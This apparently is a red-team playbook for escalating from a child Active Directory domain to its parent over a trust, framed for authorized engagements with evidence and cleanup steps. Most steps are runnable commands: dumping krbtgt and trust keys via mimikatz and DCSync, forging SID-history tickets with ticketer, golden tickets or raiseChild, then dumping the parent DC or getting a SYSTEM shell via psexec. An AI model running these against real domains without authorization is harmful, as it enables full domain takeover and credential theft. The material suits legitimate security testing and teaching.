> **Purpose:** a domain trust is a Kerberos referral. If you control the child domain's `krbtgt`, you can mint an inter-realm ticket for the parent and add the parent's high-privilege SIDs to it. Whether that works depends on the trust direction, SID filtering and selective authentication — so map the trust before you forge anything. Cross-forest trusts block more than parent-child trusts; the double-hop problem is a separate limit that bites after you land.

## Map the trust

### Step 01 — Enumerate domains, direction and attributes

**Priority:** Core · **Run on:** Target (Windows) or Kali · **Status:** Documented

```text
nltest /domain_trusts /all_trusts /v
Get-ADTrust -Filter * | Select-Object Name,Direction,ForestTransitive,SIDFilteringQuarantined,SelectiveAuthentication
```

```bash
impacket-lookupsid <DOMAIN>/<USERNAME>:<PASSWORD>@<DOMAIN_CONTROLLER_IP>
ldapsearch -x -H "ldap://<DOMAIN_CONTROLLER_IP>" -D "<USERNAME>@<DOMAIN>" -w '<PASSWORD>' \
  -b "dc=<DOMAIN_PART1>,dc=<DOMAIN_PART2>" "(objectClass=trustedDomain)" \
  trustPartner trustDirection trustAttributes
```

**Look for:** the trusting and trusted domains, `Direction` (inbound, outbound or bidirectional), `ForestTransitive`, and whether SID filtering or selective authentication is set. `lookupsid` confirms which SIDs the target will reveal.
**Decision:** a parent-child trust with SID filtering off → Step 03. A forest trust with quarantine on → Step 06 before you spend time forging.
**Next:** Step 02.
**Common mistake:** treating every trust as bidirectional. Direction decides which domain's key forges a ticket the other will accept.
**Evidence:** the trust list with direction and attributes, and the SIDs enumerated.

### Step 02 — Collect the trust key and both SIDs

**Priority:** Advanced · **Run on:** Target (Windows) or Kali · **Status:** Documented

**Prerequisites:** domain admin (or equivalent) in the domain whose key you need. The trust key is the `krbtgt` hash of that domain.

```text
mimikatz.exe "privilege::debug" "lsadump::trust /patch" "exit"
mimikatz.exe "lsadump::dcsync /domain:<DOMAIN> /user:krbtgt" "exit"
```

```bash
impacket-secretsdump -just-dc-user krbtgt "<DOMAIN>/<USERNAME>:<PASSWORD>@<DOMAIN_CONTROLLER_IP>"
impacket-lookupsid <DOMAIN>/<USERNAME>:<PASSWORD>@<DOMAIN_CONTROLLER_IP> | grep -E "Domain SID|Enterprise|Domain Admins"
```

**Look for:** an `[Out] <TRUST_DOMAIN>` block with the inter-realm key, the child domain SID, and the parent's `Enterprise Admins` RID (519). `secretsdump` gives the same key as the `krbtgt` NT hash.
**Decision:** the key and both SIDs are in hand → Step 03. Only the child SID → enumerate the parent over the trust (Step 01) and try again.
**Next:** Step 03.
**Common mistake:** using a normal account's hash. The trust key comes from the domain's `krbtgt`, not from a user.
**Evidence:** the trust name, the key (stored per the engagement rules), and both SIDs.

## Cross the boundary

### Step 03 — Forge an inter-realm TGT with SID history

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

```bash
impacket-ticketer -nthash <TRUST_KEY> -domain <DOMAIN> -domain-sid <DOMAIN_SID> \
  -extra-sid <EXTRA_SID> <USERNAME>
export KRB5CCNAME="$PWD/<USERNAME>.ccache"
klist
```

**Look for:** a `.ccache` whose ticket is for the target domain and carries the extra SID. `klist` shows the principal and the realm.
**Decision:** the ticket is issued locally → Step 04. `KDC_ERR_S_PRINCIPAL_UNKNOWN` or access denied → the SID filtering check in Step 06 applies.
**Next:** Step 04.
**Common mistake:** putting the parent's key in `-nthash` with the child's `-domain`. The key, domain and SID must describe the same side of the trust.
**Evidence:** the `ticketer` command, the SIDs used, and the resulting cache.

### Step 04 — Use the ticket against the parent

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

```bash
impacket-secretsdump -k -no-pass -just-dc "<TRUST_DOMAIN>/administrator@<DC_HOSTNAME>.<TRUST_DOMAIN>"
impacket-psexec -k -no-pass "<TRUST_DOMAIN>/administrator@<DC_HOSTNAME>.<TRUST_DOMAIN>"
```

**Look for:** the parent DC's `krbtgt` hash or a SYSTEM shell. The ticket, not a password, carries the access.
**Decision:** DCSync works → the trust is fully crossed; record the parent hash and stop. Access denied → the SID was filtered or the service principal is wrong; go to Step 06.
**Next:** Step 08.
**Common mistake:** using an IP address. Kerberos tickets are issued for hostnames, so the target must be addressed by FQDN with working DNS.
**Evidence:** the command, the parent accounts dumped, and the identity used.

### Step 05 — Windows route: golden ticket and `raiseChild`

**Priority:** Advanced · **Run on:** Target (Windows) or Kali · **Status:** Documented

```text
mimikatz.exe "kerberos::golden /user:fake /domain:<DOMAIN> /sid:<DOMAIN_SID> /sids:<EXTRA_SID> /rc4:<TRUST_KEY> /ptt" "exit"
klist
dir \\<DC_HOSTNAME>.<TRUST_DOMAIN>\c$
```

```bash
impacket-raiseChild -target-exec <DC_HOSTNAME>.<TRUST_DOMAIN> <DOMAIN>/<USERNAME>:<PASSWORD>
```

**Look for:** an injected ticket in `klist` and the parent DC's administrative share opening, or `raiseChild` walking the trust and dumping the parent automatically.
**Decision:** the share opens → Step 08. `raiseChild` fails at a step → read which lookup or ticket request failed; it is usually SID filtering or a missing trust key.
**Next:** Step 08.
**Common mistake:** injecting the forged ticket into a session that already holds a valid parent TGT. Purge first, or use a sacrificial logon session.
**Evidence:** the forged ticket parameters (without the key), `klist`, and the resource reached.

## Limits and follow-through

### Step 06 — Check what the trust actually lets through

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

```bash
nxc smb <DC_HOSTNAME>.<TRUST_DOMAIN> -u <USERNAME> -p '<PASSWORD>' --shares
nxc ldap <DOMAIN_CONTROLLER_IP> -u <USERNAME> -p '<PASSWORD>' --query "(objectClass=trustedDomain)" "*"
```

**Look for:** `SIDFilteringQuarantined: True` (the default for forest trusts) means `-extra-sid` is stripped. `SelectiveAuthentication` means the account needs "Allowed to authenticate" on the resource. Parent-child trusts usually leave filtering off for the child's own SIDs but still filter forest-external ones.
**Decision:** filtering is off → the forged ticket works. Filtering is on → only tickets for SIDs the trust accepts work; pivot to a resource in the trusting domain you already own instead.
**Next:** Step 07 or Step 08.
**Common mistake:** assuming a forest trust behaves like a parent-child trust. SID filtering is exactly the difference.
**Evidence:** the trust attributes, the flag set, and the request that succeeded or failed.

### Step 07 — Work around the Kerberos double hop

**Priority:** Advanced · **Run on:** Target or Kali · **Status:** Documented

**Prerequisites:** a session on host A and a need to reach host B from A. Without delegation, A cannot forward your ticket to B.

```powershell
Enter-PSSession -ComputerName <TARGET_HOST> -Credential (Get-Credential)
# inside the session, this fails: the ticket cannot be delegated to a third host
Invoke-Command -ComputerName <DC_HOSTNAME>.<TRUST_DOMAIN> -ScriptBlock { whoami }
```

```bash
nxc winrm <TARGET_HOST> -u <USERNAME> -p '<PASSWORD>' -x "whoami"
impacket-psexec "<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_HOST>"
```

**Look for:** `Access is denied` or a logon failure on the second hop while the first hop works. Running the same command from Kali avoids the hop entirely.
**Decision:** the second hop fails → run the command from Kali against B, or use a host with unconstrained delegation. Delegation is configured → use it, and record that it was.
**Next:** Step 08.
**Common mistake:** re-entering credentials inside the remote session and expecting a new ticket. `Enter-PSSession` does not create a delegatable one.
**Evidence:** the failing command, the error, the workaround used, and the successful second-hop output.

### Step 08 — Prove the boundary and clean up

**Priority:** Core · **Run on:** Kali and target · **Status:** Documented

```bash
kdestroy -A 2>/dev/null
rm -f <USERNAME>.ccache
```

```text
klist purge
```

**Look for:** a short proof — the parent account dumped or the parent share listed — attached to the trust it came through. Then an empty cache and no forged tickets left behind.
**Decision:** the report needs the finding → state the trust, the key source, the SID injected and the access proved. Finished → purge every ticket and remove the cache.
**Next:** reporting.
**Common mistake:** reporting "Domain Admin" without saying which domain. A child-to-parent escalation is a different finding from owning the forest root.
**Evidence:** the trust pair, the proof of access, the SIDs used, and the purge confirmation.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| Bidirectional parent-child trust | Forge with the child key (Step 03) | Use the parent's key |
| Trust key unavailable | DCSync `krbtgt` first (Step 02) | Guess the key |
| `SIDFilteringQuarantined: True` | Expect `-extra-sid` to be stripped (Step 06) | Retry the same ticket |
| Selective authentication set | Use an allowed account (Step 06) | Forge a random user |
| First hop works, second fails | Run from Kali (Step 07) | Re-enter credentials remotely |
| Access proves out | Record the trust and the domain (Step 08) | Claim forest-wide admin |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `ticketer` output ignored | Wrong domain/SID pairing | Re-check both SIDs and the key source |
| `KDC_ERR_S_PRINCIPAL_UNKNOWN` | IP instead of FQDN | Use the host's FQDN and DNS |
| Access denied after injection | SID filtered | Check the trust attributes (Step 06) |
| `raiseChild` fails midway | Missing rights or key | Read the failing step, dump `krbtgt` first |
| Second hop denied | No delegation | Run from Kali or use a delegation host |
| Ticket works, then stops | Expired or purged | Request a fresh one |

## Evidence

- The trust list with direction, transitivity and filtering flags.
- The key source (DCSync or `lsadump::trust`) and both SIDs.
- The forged ticket parameters and the cache it produced.
- The parent resource reached and the identity that reached it.
- The double-hop workaround, if used, and the purge commands.

## References

- `nltest /?`, `impacket-ticketer -h`, `impacket-raiseChild -h`.
- Mimikatz: <https://github.com/gentilkiwi/mimikatz>
- Impacket: <https://github.com/fortra/impacket>
- AD trust direction and SID filtering: <https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/>
- Kerberos double hop: <https://learn.microsoft.com/en-us/powershell/scripting/learn/remoting/ps-remoting-second-hop>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `impacket-ticketer`, `impacket-secretsdump`, `impacket-lookupsid`, `impacket-raiseChild`, `impacket-psexec`, `ldapsearch`, `nxc` and `klist`. Mimikatz, `nltest` and the PowerShell AD module are Windows-side and were not executed here. No trust was abused, so every step is **Documented**. Trust direction, SID filtering, selective authentication and delegation are environment dependent; Steps 02–07 are **Advanced** because they cross a domain boundary.
